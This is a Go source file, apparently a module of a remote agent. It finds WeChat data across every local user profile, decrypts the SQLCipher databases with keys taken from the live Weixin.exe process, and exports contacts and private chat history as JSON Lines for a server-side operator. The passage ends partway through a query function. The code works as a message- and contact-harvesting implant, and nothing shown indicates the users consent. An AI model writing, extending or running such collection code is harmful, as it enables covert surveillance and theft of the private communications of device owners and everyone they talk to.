//go:build linux || windows || darwin
// +build linux windows darwin

package main

import (
	"database/sql"
	"encoding/json"
	"fmt"
	"io"
	"io/fs"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"

	_ "modernc.org/sqlite"
)

const (
	wechatHistoryMaxDBBytes = 64 << 20 // 64 MB
	wechatHistoryMaxRows    = 200
	// wechatContactOutputBudget keeps the contact JSON Lines envelope safely
	// inside the server's 1 MiB per-task result cap so rows are never split.
	wechatContactOutputBudget = 900 * 1024
)

type wechatFilter struct {
	Filter    string `json:"filter"`
	Contact   string `json:"contact"`
	StartTime string `json:"start_time"`
	EndTime   string `json:"end_time"`
}

type wechatMessage struct {
	Time      string `json:"time"`
	Sender    string `json:"sender"`     // "me" or "other"
	Contact   string `json:"contact"`    // contact name/remark
	ContactID string `json:"contact_id"` // wxid
	Type      int    `json:"type"`       // message type
	Content   string `json:"content"`    // message content (may be encrypted)
}

func handleWeChatHistory(task Task, res *TaskResult) {
	var f wechatFilter
	if task.Command != "" {
		_ = json.Unmarshal([]byte(task.Command), &f)
	}
	if f.Filter == "" {
		f.Filter = "all"
	}
	if strings.EqualFold(f.Filter, "contacts") {
		if files, _ := wechatDBFiles(); hasWeChat4Files(files) {
			res.Output = exportWeChatContacts4From(files, nil)
		} else {
			res.Output = exportWeChatContacts()
		}
		return
	}
	out := exportWeChatHistory(f)
	res.Output = out
}

// hasWeChat4Files reports whether the enumerated database files contain a
// WeChat 4.x (xwechat_files/<account>/db_storage) database.
func hasWeChat4Files(files []string) bool {
	for _, f := range files {
		if isWeChatV4Path(f) {
			return true
		}
	}
	return false
}

// exportWeChatContacts4 handles a contacts collection on a host with WeChat
// 4.x data: the 4.x contact databases are decrypted with live-process keys,
// while legacy 3.x databases keep using the existing path. The envelope is
// identical to exportWeChatContacts (=== wechat contacts === + JSON Lines +
// # diagnostic comments).
func exportWeChatContacts4() string {
	files, probed := wechatDBFiles()
	return exportWeChatContacts4From(files, probed)
}

// exportWeChatContacts4From merges the 4.x and legacy 3.x address books into
// one envelope: every JSON row is emitted first, then the diagnostics, with
// "# total_contacts" recomputed over the merged rows.
func exportWeChatContacts4From(files, probed []string) string {
	if len(files) == 0 {
		var sb strings.Builder
		sb.WriteString("=== wechat contacts ===\n")
		sb.WriteString("(WeChat data directory not found or not on Windows)\n")
		fmt.Fprintf(&sb, "# probed: %d containers, 0 db files\n", len(probed))
		return sb.String()
	}
	v4Lines, v4Diag := wechat4ContactLines(files)
	_, legacy := splitWeChat4Files(files)
	var legacyLines []string
	var legacyDiag []string
	if len(legacy) > 0 {
		// The legacy collector re-enumerates nothing: it is fed exactly the
		// non-v4 files this task already discovered.
		legacyOut := exportWeChatContactsFrom(legacy, nil)
		for _, line := range strings.Split(legacyOut, "\n") {
			switch {
			case strings.HasPrefix(line, "{"):
				legacyLines = append(legacyLines, line)
			case strings.HasPrefix(line, "#") && !strings.HasPrefix(line, "# total_contacts="):
				legacyDiag = append(legacyDiag, line)
			}
		}
	}
	seen := make(map[string]bool)
	merged := make([]string, 0, len(v4Lines)+len(legacyLines))
	addLines := func(lines []string) {
		for _, line := range lines {
			var c wechatContact
			if json.Unmarshal([]byte(line), &c) != nil || c.Wxid == "" {
				continue
			}
			key := strings.ToLower(c.Wxid)
			if seen[key] {
				continue
			}
			seen[key] = true
			merged = append(merged, line)
		}
	}
	addLines(v4Lines)
	addLines(legacyLines)
	var sb strings.Builder
	sb.WriteString("=== wechat contacts ===\n")
	for _, line := range merged {
		sb.WriteString(line)
		sb.WriteString("\n")
	}
	if len(merged) == 0 {
		sb.WriteString("(no readable contacts found)\n")
	}
	fmt.Fprintf(&sb, "# total_contacts=%d\n", len(merged))
	sb.WriteString(v4Diag)
	for _, line := range legacyDiag {
		sb.WriteString(line)
		sb.WriteString("\n")
	}
	return sb.String()
}

// wechatContainers returns candidate account-container dirs: the current
// user's legacy + modern layouts plus every local profile's legacy, modern
// and OneDrive-synced layouts. The agent often runs as SYSTEM or another
// account than the WeChat login, in which case %APPDATA%/%USERPROFILE% point
// at the wrong profile — enumerating C:\Users covers that.
func wechatContainers() []string {
	var containers []string
	seen := make(map[string]struct{})
	add := func(p string) {
		if p == "" {
			return
		}
		key := strings.ToLower(filepath.Clean(p))
		if _, dup := seen[key]; dup {
			return
		}
		seen[key] = struct{}{}
		containers = append(containers, p)
	}
	if appdata := os.Getenv("APPDATA"); appdata != "" {
		add(filepath.Join(appdata, "Tencent", "WeChat"))
	}
	if home := os.Getenv("USERPROFILE"); home != "" {
		add(filepath.Join(home, "Documents", "WeChat Files"))
		// WeChat 4.x keeps its account tree under xwechat_files (the
		// encrypted db_storage layout) instead of WeChat Files/<wxid>/Msg.
		add(filepath.Join(home, "Documents", "xwechat_files"))
		add(filepath.Join(home, "OneDrive", "Documents", "xwechat_files"))
	}
	drive := os.Getenv("SystemDrive")
	if drive == "" {
		drive = `C:`
	}
	for _, p := range wechatProfileContainers(filepath.Join(drive+`\`, "Users")) {
		add(p)
	}
	return containers
}

// wechatProfileContainers expands a Users root (e.g. C:\Users) into per-user
// candidate containers. Pure (no env reads) so it is unit-testable.
func wechatProfileContainers(usersRoot string) []string {
	var out []string
	if usersRoot == "" {
		return out
	}
	entries, err := os.ReadDir(usersRoot)
	if err != nil {
		return out
	}
	for _, e := range entries {
		if !e.IsDir() {
			continue
		}
		name := e.Name()
		// Service / template profiles never hold WeChat data.
		if strings.HasPrefix(name, "Default") || name == "Public" || name == "All Users" {
			continue
		}
		home := filepath.Join(usersRoot, name)
		out = append(out,
			filepath.Join(home, "AppData", "Roaming", "Tencent", "WeChat"),
			filepath.Join(home, "Documents", "WeChat Files"),
			filepath.Join(home, "OneDrive", "Documents", "WeChat Files"),
			filepath.Join(home, "Documents", "xwechat_files"),
			filepath.Join(home, "OneDrive", "Documents", "xwechat_files"),
		)
	}
	return out
}

// wechatMsgRoots expands account containers into per-account Msg directories.
// Pure (no env/OS reads) so it is unit-testable on any platform.
func wechatMsgRoots(containers []string) []string {
	var roots []string
	seen := make(map[string]struct{})
	for _, container := range containers {
		entries, err := os.ReadDir(container)
		if err != nil {
			continue
		}
		for _, e := range entries {
			if !e.IsDir() {
				continue
			}
			msgDir := filepath.Join(container, e.Name(), "Msg")
			if _, err := os.Stat(msgDir); err != nil {
				continue
			}
			// Windows paths are case-insensitive; env- and profile-derived
			// spellings of the same dir must collapse.
			key := strings.ToLower(msgDir)
			if _, dup := seen[key]; dup {
				continue
			}
			seen[key] = struct{}{}
			roots = append(roots, msgDir)
		}
	}
	return roots
}

// wechatDBFiles enumerates candidate database files: the legacy
// WeChat Files/<wxid>/Msg tree plus the WeChat 4.x db_storage tree. Newer
// clients encrypt every page (SQLCipher), but enumerating them still lets the
// caller report "encrypted, key required" once instead of probing them as
// broken SQLite files.
func wechatDBFiles() ([]string, []string) {
	containers := wechatContainers()
	seen := make(map[string]bool)
	var infos []os.FileInfo
	var files []string
	add := func(path string) {
		key := strings.ToLower(filepath.Clean(path))
		if seen[key] {
			return
		}
		seen[key] = true
		// Profile aliases (e.g. C:\Users\name. vs C:\Users\name) reach the
		// same tree through different spellings, and junctions add more. Path
		// cleaning alone cannot see that; file identity can.
		info, err := os.Stat(path)
		if err != nil {
			return
		}
		for _, prev := range infos {
			if os.SameFile(prev, info) {
				return
			}
		}
		infos = append(infos, info)
		files = append(files, path)
	}
	for _, container := range containers {
		entries, err := os.ReadDir(container)
		if err != nil {
			continue
		}
		for _, e := range entries {
			if !e.IsDir() {
				continue
			}
			account := filepath.Join(container, e.Name())
			// Legacy: <account>/Msg/*.db (flat).
			msgDir := filepath.Join(account, "Msg")
			if msgs, err := os.ReadDir(msgDir); err == nil {
				for _, f := range msgs {
					if !f.IsDir() && strings.HasSuffix(strings.ToLower(f.Name()), ".db") {
						add(filepath.Join(msgDir, f.Name()))
					}
				}
			}
			// 4.x: <account>/db_storage/{message,contact,...}/*.db
			storage := filepath.Join(account, "db_storage")
			if st, err := os.Stat(storage); err != nil || !st.IsDir() {
				continue
			}
			collected := 0
			_ = filepath.WalkDir(storage, func(path string, d fs.DirEntry, err error) error {
				if err != nil || collected >= 500 {
					return nil
				}
				if d.IsDir() {
					return nil
				}
				if strings.HasSuffix(strings.ToLower(d.Name()), ".db") {
					add(path)
					collected++
				}
				return nil
			})
		}
	}
	sort.Strings(files)
	return files, containers
}

// wechatIsPlainSQLite checks the 16-byte SQLite magic. WeChat 3.x/4.x
// SQLCipher databases begin with a random per-database salt, so probing them
// with SQLite only yields "file is not a database" for every shard.
func wechatIsPlainSQLite(path string) bool {
	f, err := os.Open(path)
	if err != nil {
		return false
	}
	defer f.Close()
	buf := make([]byte, 16)
	if _, err := io.ReadFull(f, buf); err != nil {
		return false
	}
	return string(buf) == "SQLite format 3\x00"
}

// wechatContact is one row of a readable contact table.
// Kind values: person/group/official are inferred from the wxid convention
// (4.x and legacy rows without relationship metadata); friend, group_member
// and stranger come from the WeChat 3.9 Contact.Type relationship bitmask.
const (
	wechatKindPerson   = "person"
	wechatKindGroup    = "group"
	wechatKindOfficial = "official"
	// WeChat 3.9's Contact.Type bitmask distinguishes real friends from people
	// that are only cached because they share a room. Emitting those as
	// "person" made a 162-friend address book look like 2500 people.
	wechatKindFriend      = "friend"
	wechatKindGroupMember = "group_member"
	wechatKindStranger    = "stranger"
)

type wechatContact struct {
	Wxid     string `json:"wxid"`
	Nickname string `json:"nickname"`
	Alias    string `json:"alias"`
	Remark   string `json:"remark"`
	Type     int    `json:"type"`
	Kind     string `json:"kind"`
	// Description is the WeChat 4.x contact signature/description column (the
	// contact's "what's up" text); it is absent on most 3.x exports and omitted
	// from JSON when empty.
	Description string `json:"description,omitempty"`
	// Account is the owning WeChat account (the xwechat_files/<wxid>_<n> or
	// WeChat Files/<wxid> directory); useful when several accounts are present.
	Account string `json:"account,omitempty"`
}

// wechatContactKind classifies a wxid by the conventions every WeChat version
// follows: `<id>@chatroom` are group chats, `gh_...` are 公众号/服务号 accounts,
// everything else is a person.
func wechatContactKind(wxid string) string {
	id := strings.ToLower(strings.TrimSpace(wxid))
	switch {
	case strings.HasSuffix(id, "@chatroom"):
		return wechatKindGroup
	case strings.HasPrefix(id, "gh_"):
		return wechatKindOfficial
	default:
		return wechatKindPerson
	}
}

// wechatAliasFor applies WeChat's own display rule: a contact without a custom
// 微信号 shows its wxid. Room/公众号 ids (@...) have no 微信号 and keep "".
func wechatAliasFor(wxid, alias string) string {
	if alias != "" {
		return alias
	}
	if wxid == "" || strings.Contains(wxid, "@") {
		return ""
	}
	return wxid
}

// wechatSystemOfficialIDs are WeChat's built-in service accounts. Some of them
// carry a Contact.Type without the verify bit (weixin, filehelper, fmessage),
// so the type bitmask alone would misreport them as friends.
var wechatSystemOfficialIDs = map[string]bool{
	"weixin":                    true,
	"filehelper":                true,
	"fmessage":                  true,
	"floatbottle":               true,
	"tmessage":                  true,
	"medianote":                 true,
	"notifymessage":             true,
	"newsapp":                   true,
	"officialaccounts":          true,
	"mphelper":                  true,
	"qmessage":                  true,
	"qqmail":                    true,
	"brandsessionholder":        true,
	"brandservicesessionholder": true,
	"jinsuiqqcard":              true,
	"exmail_tool":               true,
	"@opencustomerservicemsg":   true,
	"weibo":                     true,
	"lbs":                       true,
}

// wechatLegacyContactKind classifies one WeChat 3.9 Contact row from its actual
// table metadata rather than guessing from the wxid. The low bits of Contact.Type
// are the relationship flags: bit0 = in my address book (a real friend), bit1 =
// the other side added me, bit2 = a non-friend room member cached from a group.
// A row can carry more bits (hide-moments, only-chat, star, ...); masking the low
// bits keeps those real friends classified as friends.
//
// It returns "" for rows that must never appear as contacts: the logged-in
// account itself and tombstoned rows (DelFlag != 0).
func wechatLegacyContactKind(wxid string, typ, verifyFlag, delFlag int, selfWxid string) string {
	id := strings.ToLower(strings.TrimSpace(wxid))
	if id == "" {
		return ""
	}
	if strings.HasSuffix(id, "@chatroom") {
		return wechatKindGroup
	}
	if selfWxid != "" && id == strings.ToLower(strings.TrimSpace(selfWxid)) {
		return ""
	}
	if delFlag != 0 {
		return ""
	}
	if strings.HasPrefix(id, "gh_") || verifyFlag != 0 || wechatSystemOfficialIDs[id] {
		return wechatKindOfficial
	}
	if typ&1 != 0 {
		return wechatKindFriend
	}
	if typ&4 != 0 {
		return wechatKindGroupMember
	}
	return wechatKindStranger
}

// wechatContactTables lists the address-book table spellings this extractor
// knows, in preference order. WeChat 3.x keeps them in `rcontact` (MicroMsg.db);
// 4.x uses `contact` (db_storage/contact/contact.db). Reading only `contact`
// answered "no contacts" for every 3.x install, which is where most of the
// "some WeChat ids are missing" reports come from.
var wechatContactTables = []string{"contact", "rcontact"}

// wechatFindContactTable returns the actual spelling of the contact table, or
// "" when this database has none.
func wechatFindContactTable(db *sql.DB) string {
	for _, candidate := range wechatContactTables {
		found, err := wechatHasTable(db, candidate)
		if err != nil {
			return ""
		}
		if found {
			return candidate
		}
	}
	// Case-insensitive fallback: a schema that spells the table differently
	// (RContact, Contact) still holds the address book.
	for _, candidate := range wechatContactTables {
		rows, err := db.Query("SELECT name FROM sqlite_master WHERE type='table' AND lower(name)=? LIMIT 1", candidate)
		if err != nil {
			return ""
		}
		if rows.Next() {
			var table string
			if rows.Scan(&table) == nil && table != "" {
				rows.Close()
				return table
			}
		}
		rows.Close()
	}
	return ""
}

// queryWeChatLegacyContacts reads a WeChat 3.9 contact table with the extra
// metadata required for relationship classification. ok=false means the table
// has no numeric Type column (older fixtures / other WeChat schemas), so the
// caller keeps the convention-based queryWeChatContacts path.
func queryWeChatLegacyContacts(db *sql.DB, selfWxid string) ([]wechatContact, bool) {
	table := wechatFindContactTable(db)
	if table == "" {
		return nil, false
	}
	cols, err := wechatTableColumns(db, table)
	if err != nil || !cols["type"] {
		return nil, false
	}
	pick := func(names ...string) string {
		for _, n := range names {
			if cols[n] {
				return n
			}
		}
		return ""
	}
	user := pick("username", "user_name", "wxid")
	if user == "" {
		return nil, false
	}
	nick := pick("nickname", "nick_name")
	alias := pick("alias")
	remark := pick("remark")
	desc := pick("description", "signature")
	expr := func(name string) string {
		if name == "" {
			return "''"
		}
		return `IFNULL("` + name + `",'')`
	}
	num := func(name string) string {
		if name == "" || !cols[name] {
			return "0"
		}
		return `IFNULL("` + name + `",0)`
	}
	selectCols := expr(user) + ", " + expr(nick) + ", " + expr(alias) + ", " + expr(remark) +
		", " + num("type") + ", " + num("verifyflag") + ", " + num("delflag") + ", " + expr(desc)
	rows, err := db.Query(`SELECT ` + selectCols + ` FROM "` + table + `"`) // #nosec G202 -- table and column names come from this database's own PRAGMA schema, never request input.
	if err != nil {
		return nil, false
	}
	defer rows.Close()
	var out []wechatContact
	for rows.Next() {
		var c wechatContact
		var typ, verifyFlag, delFlag int64
		if rows.Scan(&c.Wxid, &c.Nickname, &c.Alias, &c.Remark, &typ, &verifyFlag, &delFlag, &c.Description) != nil {
			continue
		}
		c.Wxid = strings.TrimSpace(c.Wxid)
		kind := wechatLegacyContactKind(c.Wxid, int(typ), int(verifyFlag), int(delFlag), selfWxid)
		if kind == "" {
			continue
		}
		c.Kind = kind
		c.Type = int(typ)
		c.Alias = wechatAliasFor(c.Wxid, c.Alias)
		out = append(out, c)
	}
	return out, rows.Err() == nil
}

// queryWeChatContacts reads the contact table when the db is plaintext.
// WeChat 3.x and 4.x use different table AND column spellings; identifiers are
// matched case-insensitively and only present columns are selected.
func queryWeChatContacts(db *sql.DB) []wechatContact {
	table := wechatFindContactTable(db)
	if table == "" {
		return nil
	}
	cols, err := wechatTableColumns(db, table)
	if err != nil {
		return nil
	}
	pick := func(names ...string) string {
		for _, n := range names {
			if cols[n] {
				return n
			}
		}
		return ""
	}
	user := pick("username", "user_name", "wxid")
	if user == "" {
		return nil
	}
	nick := pick("nickname", "nick_name")
	alias := pick("alias")
	remark := pick("remark")
	desc := pick("description", "signature")
	typeCol := pick("type", "local_type")

	expr := func(name string) string {
		if name == "" {
			return "''"
		}
		return `IFNULL("` + name + `",'')`
	}
	selectCols := expr(user) + ", " + expr(nick) + ", " + expr(alias) + ", " + expr(remark)
	typeExpr := "0"
	if typeCol != "" {
		typeExpr = `IFNULL("` + typeCol + `",0)`
	}
	selectCols += ", " + typeExpr
	descExpr := "''"
	if desc != "" {
		descExpr = `IFNULL("` + desc + `",'')`
	}
	selectCols += ", " + descExpr

	rows, err := db.Query(`SELECT ` + selectCols + ` FROM "` + table + `"`) // #nosec G202 -- table and column names come from this database's own schema, not request input; every one is double-quoted.
	if err != nil {
		return nil
	}
	defer rows.Close()
	var out []wechatContact
	for rows.Next() {
		var c wechatContact
		var typ int64
		if rows.Scan(&c.Wxid, &c.Nickname, &c.Alias, &c.Remark, &typ, &c.Description) != nil {
			continue
		}
		if c.Wxid == "" {
			continue
		}
		// WeChat shows the wxid itself as the 微信号 for a contact that never set
		// one. Leaving Alias empty made the console print "—" in the 微信号 column
		// for most of the address book. Room/公众号 ids have no 微信号 at all, so
		// those keep an empty alias.
		c.Alias = wechatAliasFor(c.Wxid, c.Alias)
		c.Kind = wechatContactKind(c.Wxid)
		c.Type = int(typ)
		out = append(out, c)
	}
	return out
}

// wechatMaxDerivedRows bounds the rows each message table is sampled for the
// address-book top-up. A full DISTINCT over a multi-hundred-MB MSG shard is a
// table scan; the first N rows already name every talker an active profile has.
const wechatMaxDerivedRows = 20000

// wechatDBTalkerIDs returns the talker ids this database stores messages for.
//
// The address-book top-up uses it: a friend whose `contact` row was pruned (the
// chat remains), or a contact that only ever appears in a message shard, never
// reached the exported list. Every id is tagged with its kind, so the console can
// show people by default and reveal groups on request; unresolved numeric talker
// ids are dropped rather than printed as if they were wxids.
func wechatDBTalkerIDs(db *sql.DB) []string {
	var out []string
	seen := make(map[string]struct{})
	add := func(id string) {
		id = strings.TrimSpace(id)
		if id == "" {
			return
		}
		if _, dup := seen[id]; dup {
			return
		}
		seen[id] = struct{}{}
		out = append(out, id)
	}
	// `MSG` is the 3.x spelling, `message` the newer one; both may carry a text
	// talker or a numeric one resolved through Name2ID.
	for _, table := range []string{"MSG", "message"} {
		cols, err := wechatTableColumns(db, table)
		if err != nil || len(cols) == 0 {
			continue
		}
		switch {
		case cols["strtalker"]:
			rows, err := db.Query(`SELECT StrTalker FROM "`+table+ // #nosec G202 -- `table` is one of two fixed internal spellings (MSG/message), never request input.
				`" WHERE StrTalker IS NOT NULL AND StrTalker != '' LIMIT ?`, wechatMaxDerivedRows)
			if err != nil {
				continue
			}
			for rows.Next() {
				var id string
				if rows.Scan(&id) == nil {
					add(id)
				}
			}
			rows.Close()
		case cols["talkerid"]:
			// TalkerId is TEXT on the legacy `message` table (it already holds the
			// wxid) and INTEGER on MSG (resolved through Name2ID). Read it as text and
			// decide per row instead of assuming one layout.
			idx := wechatName2IDIndex(db)
			rows, err := db.Query(`SELECT CAST(TalkerId AS TEXT) FROM "`+table+ // #nosec G202 -- `table` is one of two fixed internal spellings (MSG/message), never request input.
				`" WHERE TalkerId IS NOT NULL LIMIT ?`, wechatMaxDerivedRows)
			if err != nil {
				continue
			}
			for rows.Next() {
				var raw string
				if rows.Scan(&raw) != nil {
					continue
				}
				raw = strings.TrimSpace(raw)
				if raw == "" {
					continue
				}
				if n, err := strconv.ParseInt(raw, 10, 64); err == nil {
					if name, ok := idx[n]; ok {
						add(name)
					}
					continue
				}
				add(raw)
			}
			rows.Close()
		}
	}
	sort.Strings(out)
	return out
}

// exportWeChatContacts returns JSON Lines for every readable contact table.
func exportWeChatContacts() string {
	files, probed := wechatDBFiles()
	return exportWeChatContactsFrom(files, probed)
}

// wechatSelfWxid extracts the logged-in account's own wxid from the original
// (still encrypted) profile paths. The decrypted copies in the temp cache use
// flattened names, so the account directory must be read before decryption.
// WeChat 3.x folders are WeChat Files/<wxid>/; 4.x folders add a numeric
// suffix (xwechat_files/<wxid>_<digits>/).
func wechatSelfWxid(files []string) string {
	for _, p := range files {
		if !strings.EqualFold(filepath.Base(p), "MicroMsg.db") {
			continue
		}
		acc := strings.TrimSpace(wechatAccountOf(p))
		low := strings.ToLower(acc)
		if !strings.HasPrefix(low, "wxid_") {
			continue
		}
		// WeChat 4.x account folders are <wxid>_<4 hex chars>; legacy folders
		// are the bare wxid (whose random tail never contains an underscore).
		if isWeChatV4Path(p) {
			if i := strings.LastIndex(low, "_"); i > len("wxid_") && len(low)-i-1 >= 2 {
				acc = acc[:i]
			}
		}
		return acc
	}
	return ""
}

// exportWeChatContactsFrom is exportWeChatContacts over an explicit database
// list (used by the 4.x + legacy merge).
func exportWeChatContactsFrom(files []string, probed []string) string {
	var sb strings.Builder
	sb.WriteString("=== wechat contacts ===\n")
	if len(files) == 0 {
		sb.WriteString("(WeChat data directory not found or not on Windows)\n")
		fmt.Fprintf(&sb, "# probed: %d containers, 0 db files\n", len(probed))
		if len(probed) > 0 {
			fmt.Fprintf(&sb, "# containers: %s\n", strings.Join(probed, "; "))
		}
		return sb.String()
	}
	// Identify the logged-in account from the ORIGINAL paths before any
	// decryption rewrites them into the flattened temp cache names.
	selfWxid := wechatSelfWxid(files)
	seen := make(map[string]bool)
	total := 0
	var encrypted []string
	// WeChat 4.x databases (xwechat_files/<account>/db_storage) use SQLCipher 4
	// with per-database raw keys; decrypt those first with the live-process
	// key while Weixin.exe is running. Anything that stays encrypted falls
	// through to the legacy 3.x path below.
	legacyFiles, v4Files := splitWeChat4Files(files)
	var v4Decrypted wechatDecrypted
	if len(v4Files) > 0 {
		v4Decrypted = wechat4DecryptAll(v4Files)
		defer v4Decrypted.cleanup()
	}
	// Split the encrypted shards out first: decryption opens them once, and the
	// reader below keeps working on plain SQLite only.
	var readable []string
	accounts := make(map[string]string)
	for _, dbPath := range legacyFiles {
		if !wechatIsPlainSQLite(dbPath) {
			encrypted = append(encrypted, dbPath)
			continue
		}
		readable = append(readable, dbPath)
		accounts[dbPath] = wechatAccountOf(dbPath)
	}
	for _, src := range v4Files {
		if wechatIsPlainSQLite(src) {
			readable = append(readable, src)
			accounts[src] = wechatAccountOf(src)
			continue
		}
		if dst, ok := v4Decrypted.paths[src]; ok {
			readable = append(readable, dst)
			accounts[dst] = wechatAccountOf(src)
		}
	}
	decrypted := wechatDecryptAll(encrypted)
	defer decrypted.cleanup()
	// Same order as the originals: map iteration would make the output order
	// (and therefore any diff between two collections) random.
	for _, src := range encrypted {
		if dst, ok := decrypted.paths[src]; ok {
			readable = append(readable, dst)
			accounts[dst] = wechatAccountOf(src)
		}
	}
	encryptedTotal := len(encrypted)
	remaining := wechatEncryptedRemaining(encrypted, decrypted)
	// Derived (message-shard) ids are held back until every address book has been
	// read: `wechatDBFiles` sorts alphabetically, so a MSG shard can be visited
	// BEFORE MicroMsg.db/contact.db, and emitting its bare wxid first would win the
	// dedupe below and hide the row that actually carries nickname/remark/微信号.
	var derived []string
	// Collect rows first: the relationship groups go out in order (friends,
	// groups, official accounts, strangers, then room-only members), and the
	// shared byte budget below keeps a huge group-member cache from crowding
	// out the real address book.
	var buckets [5][]wechatContact
	bucketFor := func(kind string) int {
		switch kind {
		case wechatKindFriend:
			return 0
		case wechatKindGroup:
			return 1
		case wechatKindOfficial:
			return 2
		case wechatKindStranger:
			return 3
		default:
			return 4
		}
	}
	for _, dbPath := range readable {
		db, cleanup, err := openWeChatDB(dbPath)
		if err != nil {
			continue
		}
		contacts, classified := queryWeChatLegacyContacts(db, selfWxid)
		if !classified {
			contacts = queryWeChatContacts(db)
		}
		derived = append(derived, wechatDBTalkerIDs(db)...)
		cleanup()
		for _, c := range contacts {
			key := strings.ToLower(c.Wxid)
			if seen[key] {
				continue
			}
			seen[key] = true
			if c.Account == "" {
				c.Account = accounts[dbPath]
			}
			buckets[bucketFor(c.Kind)] = append(buckets[bucketFor(c.Kind)], c)
		}
	}
	// Top up with contacts that only the message shards know: a pruned
	// address-book row (the chat history remains) or a chat partner that never had
	// one. Emitted after every address book so the richer row always wins the
	// dedupe above.
	for _, id := range derived {
		key := strings.ToLower(id)
		if seen[key] {
			continue
		}
		if selfWxid != "" && key == strings.ToLower(selfWxid) {
			continue
		}
		seen[key] = true
		kind := wechatContactKind(id)
		if kind == wechatKindPerson && wechatSystemOfficialIDs[key] {
			kind = wechatKindOfficial
		}
		c := wechatContact{
			Wxid:  id,
			Alias: wechatAliasFor(id, ""),
			Kind:  kind,
		}
		buckets[bucketFor(c.Kind)] = append(buckets[bucketFor(c.Kind)], c)
	}
	// Emit against the same budget as the QQ export: the server truncates a
	// single task result at 1 MiB, and cutting in the middle of a JSON line
	// would corrupt the last contact. Diagnostic lines follow the rows, so a
	// small reserve is kept for them; whole rows are dropped, never split.
	const diagReserve = 512
	rowBudget := wechatContactOutputBudget - diagReserve
	emittedBytes := 0
	omitted := 0
	for _, bucket := range buckets {
		for _, c := range bucket {
			line, marshalErr := json.Marshal(c)
			if marshalErr != nil {
				continue
			}
			if emittedBytes+len(line)+1 > rowBudget {
				omitted++
				continue
			}
			sb.WriteString(string(line))
			sb.WriteString("\n")
			emittedBytes += len(line) + 1
			total++
		}
	}
	if total == 0 {
		sb.WriteString("(no readable contacts found)\n")
	}
	fmt.Fprintf(&sb, "# total_contacts=%d\n", total)
	if omitted > 0 {
		fmt.Fprintf(&sb, "# truncated: %d row(s) omitted to stay under the task result size cap\n", omitted)
	}
	sb.WriteString(wechatDecryptReport(v4Decrypted, wechatEncryptedRemaining(v4Files, v4Decrypted), len(v4Files)))
	sb.WriteString(wechatDecryptReport(decrypted, remaining, encryptedTotal))
	return sb.String()
}

func exportWeChatHistory(f wechatFilter) string {
	f.Filter = strings.ToLower(strings.TrimSpace(f.Filter))
	if f.Filter == "" {
		f.Filter = "all"
	}
	f.Contact = strings.ToLower(strings.TrimSpace(f.Contact))

	startTime, endTime := parseWeChatRange(f)

	var sb strings.Builder
	sb.WriteString("=== wechat history ===\n")

	files, probed := wechatDBFiles()
	if len(files) == 0 {
		sb.WriteString("(WeChat data directory not found or not on Windows)\n")
		// Diagnostic for the operator: which account containers were checked.
		// A custom FileStorage location is not discoverable here.
		fmt.Fprintf(&sb, "# probed: %d containers, 0 db files\n", len(probed))
		if len(probed) > 0 {
			fmt.Fprintf(&sb, "# containers: %s\n", strings.Join(probed, "; "))
		}
		return sb.String()
	}

	totalRows := 0
	// Contact names are shared across all db files (the same wxid shows up in
	// sharded message dbs), so index once and reuse.
	contactIndex := make(map[string]string)
	var encrypted []string
	queryErrors := 0

	// SQLCipher databases have no SQLite header. Probing them one by one produced
	// a wall of "file is not a database" errors, so they are separated out: with
	// the live client's key they get decrypted and read below, and only those
	// the key does not open are reported as encrypted.
	var readable []string
	for _, dbPath := range files {
		if wechatIsPlainSQLite(dbPath) {
			readable = append(readable, dbPath)
		} else {
			encrypted = append(encrypted, dbPath)
		}
	}
	decrypted := wechatDecryptAll(encrypted)
	defer decrypted.cleanup()
	// Decrypted copies must be read in the same order as plaintext ones so the
	// row cap stays deterministic (map iteration is not).
	for _, dbPath := range encrypted {
		if dst, ok := decrypted.paths[dbPath]; ok {
			readable = append(readable, dst)
		}
	}
	encryptedTotal := len(encrypted)
	encryptedRemaining := wechatEncryptedRemaining(encrypted, decrypted)

	for _, dbPath := range readable {
		// Global cap, not per-file: without this the 200-row limit is applied
		// to every db and a multi-db WeChat user gets 200 rows *per db*.
		remaining := wechatHistoryMaxRows - totalRows
		if remaining <= 0 {
			break
		}
		rows, err := queryWeChatDB(dbPath, f, startTime, endTime, remaining, contactIndex)
		if err != nil {
			queryErrors++
			fmt.Fprintf(&sb, "=== %s ===\nquery error: %s\n", filepath.Base(dbPath), wechatExplainDBError(dbPath, err))
			continue
		}
		for _, r := range rows {
			totalRows++
			// Output as JSON line for easy parsing
			line, _ := json.Marshal(r)
			sb.WriteString(string(line))
			sb.WriteString("\n")
		}
	}

	if totalRows == 0 {
		sb.WriteString("(no matching messages found)\n")
	}
	fmt.Fprintf(&sb, "# total_rows=%d\n", totalRows)
	sb.WriteString(wechatDecryptReport(decrypted, encryptedRemaining, encryptedTotal))
	if queryErrors > 0 {
		fmt.Fprintf(&sb, "# query_errors=%d\n", queryErrors)
	}
	return sb.String()
}

func copyLockedDBSrc(src string) (string, error) {
	fi, err := os.Stat(src)
	if err != nil {
		return "", err
	}
	if fi.Size() > wechatHistoryMaxDBBytes {
		return "", fmt.Errorf("history db too large (%d bytes, cap %d)", fi.Size(), wechatHistoryMaxDBBytes)
	}
	dst := filepath.Join(os.TempDir(), fmt.Sprintf("wechat_hist_%d.db", time.Now().UnixNano()))
	in, err := os.Open(src)
	if err != nil {
		return "", err
	}
	defer in.Close()
	out, err := os.OpenFile(dst, os.O_CREATE|os.O_WRONLY|os.O_TRUNC, 0o600)
	if err != nil {
		return "", err
	}
	_, copyErr := io.Copy(out, io.LimitReader(in, wechatHistoryMaxDBBytes+1))
	closeErr := out.Close()
	if copyErr != nil {
		os.Remove(dst)
		return "", copyErr
	}
	if closeErr != nil {
		os.Remove(dst)
		return "", closeErr
	}
	return dst, nil
}

func queryWeChatDB(dbPath string, f wechatFilter, startTime, endTime time.Time, limit int, contactIndex map[string]string) ([]wechatMessage, error) {
	db, cleanup, err := openWeChatDB(dbPath)
	if err != nil {
		return nil, err
	}
	defer cleanup()

	// Not every db carries a `contact` table — in newer WeChat layouts the
	// names live in a separate db file. Index this one when it has them, and
	// keep the shared index so nameless dbs can still be labeled later.
	hasContact, err := wechatHasTable(db, "contact")
	if err != nil {
		return nil, err
	}
	if hasContact {
		_ = loadContacts(db, contactIndex)
	}

	// A contact-only db has nothing to read, but its names are already in the
	// shared index — skip silently rather than emitting a scary query error.
	hasMsg, err := wechatHasTable(db, "message")
	if err != nil {
		return nil, err
	}
	if !hasMsg {
